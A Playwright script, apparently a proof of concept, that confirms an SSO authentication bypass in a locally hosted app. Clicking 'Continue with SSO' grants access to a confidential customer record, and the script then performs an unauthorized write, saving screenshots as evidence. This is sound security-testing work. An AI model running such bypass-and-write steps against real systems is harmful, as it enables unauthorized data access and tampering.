import { chromium } from 'playwright';
import fs from 'node:fs';

fs.mkdirSync('evidence', { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const context = await browser.newContext({
  viewport: { width: 1440, height: 900 },
  deviceScaleFactor: 1,
});
const page = await context.newPage();

// Start from the ordinary public sign-in screen in a fresh browser session.
await page.goto('http://127.0.0.1:5100/signin?ReturnUrl=%2Fcustomers%2F42', {
  waitUntil: 'networkidle',
});
await page.locator('.auth-card').waitFor();
await page.getByRole('link', { name: 'Continue with SSO' }).waitFor();
await page.screenshot({ path: 'evidence/01-start.png', fullPage: true });

// Follow the exact user-visible SSO entry point.
await page.getByRole('link', { name: 'Continue with SSO' }).click();
await page.waitForURL('**/customers/42');
await page.getByRole('heading', { name: 'Northwind Manufacturing' }).waitFor();
await page.getByText('external.user@example.net').waitFor();
await page.getByText('Renewal discount approved — confidential').waitFor();
await page.screenshot({ path: 'evidence/02-exploit.png', fullPage: true });

// Use the newly obtained authenticated state to perform a protected write.
await page.locator('#status').fill('Billing review requested');
await page.getByRole('button', { name: 'Save changes' }).click();
await page.waitForURL('**/customers/42');
await page.locator('#status').waitFor();
if ((await page.locator('#status').inputValue()) !== 'Billing review requested') {
  throw new Error('Protected status did not retain the attacker-supplied value.');
}
await page.screenshot({ path: 'evidence/03-result.png', fullPage: true });

fs.writeFileSync('evidence/final-page.html', await page.content());
fs.writeFileSync('evidence/final-url.txt', `${page.url()}\n`);

await browser.close();
